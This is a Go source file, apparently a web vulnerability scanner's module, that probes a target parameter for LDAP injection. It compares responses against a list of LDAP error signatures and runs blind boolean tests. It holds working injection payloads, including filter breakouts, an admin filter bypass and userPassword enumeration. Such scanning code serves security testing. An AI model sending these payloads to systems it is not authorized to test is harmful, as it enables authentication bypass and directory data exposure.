package modules

import (
	"context"
	"fmt"
	"strings"
)

type ldapProbe struct {
	value        string
	variant      string
	errorPattern string
}

var ldapErrorSignatures = []string{
	"ldap_search_ext_s", "ldap_search", "ldap_bind", "invalid dn syntax",
	"ipworks asp ldap", "com.sun.jndi.ldap", "javax.naming.directory",
	"unhandled exception in LDAP", "ldap_parse_result", "ldapException",
	"bad search filter", "protocol error occurred in LDAP",
	"supplied argument is not a valid ldap", "namingException",
	"org.apache.directory", "system.directoryservices", "net.sourceforge.jldap",
	"filter error", "invalid attribute description", "size limit exceeded",
	"no such object", "ldap: syntax error", "operations error",
}

func ldapErrorSignal(body, baseline string) bool {
	bodyLower, baseLower := strings.ToLower(body), strings.ToLower(baseline)
	for _, sig := range ldapErrorSignatures {
		sig = strings.ToLower(sig)
		if strings.Contains(bodyLower, sig) && !strings.Contains(baseLower, sig) {
			return true
		}
	}
	return false
}

func (r *Runner) runLDAPInjection(ctx context.Context, target ScanTarget) []ModuleFinding {
	if ok, reason := r.shouldRunModule("ldap", target); !ok {
		r.emitSkip("ldap", target, reason)
		return nil
	}

	if strings.TrimSpace(target.Parameter) == "" {
		return nil
	}

	baseline, err := r.probe(ctx, target, "")
	if err != nil {
		return nil
	}

	probes := []ldapProbe{
		{value: "*", variant: "wildcard_query", errorPattern: "ldap_wildcard"},
		{value: "*)(&", variant: "parenthesis_breakout", errorPattern: "ldap_syntax_error"},
		{value: "*)(uid=*))(|(uid=*", variant: "filter_breakout", errorPattern: "ldap_filter_breakout"},
		{value: "admin*)(|(password=*))", variant: "admin_filter_bypass", errorPattern: "ldap_admin_bypass"},
		{value: "*(|(mail=*))", variant: "attribute_enumeration", errorPattern: "ldap_attribute_enum"},
		{value: "*)(|(objectClass=*))", variant: "objectclass_wildcard", errorPattern: "ldap_filter_breakout"},
		{value: "*)(userPassword=*)", variant: "userpassword_wildcard", errorPattern: "ldap_attribute_enum"},
		{value: `*)(|(cn=*))`, variant: "cn_wildcard", errorPattern: "ldap_attribute_enum"},
		{value: "x' || '1'='1", variant: "quote_breakout", errorPattern: "ldap_quote_breakout"},
		{value: `x" || "1"="1`, variant: "dquote_breakout", errorPattern: "ldap_quote_breakout"},
		{value: "*)(cn=*))%00", variant: "null_byte_filter", errorPattern: "ldap_filter_breakout"},
		{value: ")(cn=*))(|(cn=*", variant: "boolean_true_filter", errorPattern: "ldap_boolean_true"},
		{value: `admin\2a`, variant: "hex_wildcard_escape", errorPattern: "ldap_syntax_error"},
		{value: `a))(|(objectClass=*`, variant: "double_paren_breakout", errorPattern: "ldap_filter_breakout"},
	}

	var out []ModuleFinding
	for _, p := range probes {
		if ctx.Err() != nil {
			break
		}

		rr, err := r.probe(ctx, target, p.value)
		if err != nil || isInfrastructureError(rr.Response.StatusCode) {
			continue
		}

		bodyLower := strings.ToLower(rr.Response.Body)
		baseLower := strings.ToLower(baseline.Response.Body)

		var matchedSig string
		for _, sig := range ldapErrorSignatures {
			normalizedSig := strings.ToLower(sig)
			if strings.Contains(bodyLower, normalizedSig) && !strings.Contains(baseLower, normalizedSig) {
				matchedSig = sig
				break
			}
		}

		if matchedSig != "" {
			signal := fmt.Sprintf("ldap_error_%s", p.variant)
			payloadObj := defaultPayload("ldap", p.variant, p.value, signal)
			f := r.verifyAndBuild(ctx, "ldap", target, payloadObj, baseline, rr, signal, false, false, "", "")
			if f != nil {
				f.Title = "LDAP Injection (Error-Based)"
				f.Severity = "high"
				f.Description = fmt.Sprintf("Target parameter '%s' triggered an LDAP directory error signature ('%s') when probed with '%s'.", target.Parameter, matchedSig, p.value)
				r.recordFinding(ctx, &out, f, "ldap", signal)
				return out
			}
		}
	}

	// Blind Boolean Differential Check across filter closure boundaries
	if len(out) == 0 && baseline.Response.StatusCode >= 200 && baseline.Response.StatusCode < 400 {
		booleanPairs := [][2]string{
			{"*)(objectClass=*", "*)(&(objectClass=akca_nonexistent_xyz))"},
			{")(objectClass=*", ")(&(objectClass=akca_nonexistent_xyz))"},
			{"*", "akca_nonexistent_xyz_ldap"},
		}
		for _, pair := range booleanPairs {
			truePayload, falsePayload := pair[0], pair[1]
			trueRR, errTrue := r.probe(ctx, target, truePayload)
			falseRR, errFalse := r.probe(ctx, target, falsePayload)

			if errTrue != nil || errFalse != nil || isInfrastructureError(trueRR.Response.StatusCode) || isInfrastructureError(falseRR.Response.StatusCode) {
				continue
			}
			trueLen := len(trueRR.Response.Body)
			falseLen := len(falseRR.Response.Body)
			diff := trueLen - falseLen
			if diff < 0 {
				diff = -diff
			}

			// Condition: True probe maintains successful response and differs significantly from False probe
			if (trueRR.Response.StatusCode == 200 && falseRR.Response.StatusCode != 200) ||
				(diff > 40 && resourceFingerprint(trueRR.Response.Body) != resourceFingerprint(falseRR.Response.Body)) {
				// Re-verify with negative control
				reTrue, reErr := r.probe(ctx, target, truePayload)
				if reErr == nil && reTrue.Response.StatusCode == trueRR.Response.StatusCode {
					signal := "ldap_blind_boolean"
					pObj := defaultPayload("ldap", "blind_boolean", truePayload, signal)
					f := r.verifyAndBuild(ctx, "ldap", target, pObj, falseRR, reTrue, signal, false, false, "", "")
					if f != nil {
						f.Title = "LDAP Injection (Blind Boolean-Based)"
						f.Severity = "high"
						f.Description = fmt.Sprintf("Target parameter '%s' exhibits differential behavior between boolean LDAP filter conditions ('%s' vs '%s').", target.Parameter, truePayload, falsePayload)
						r.recordFinding(ctx, &out, f, "ldap", signal)
						break
					}
				}
			}
		}
	}

	return out
}
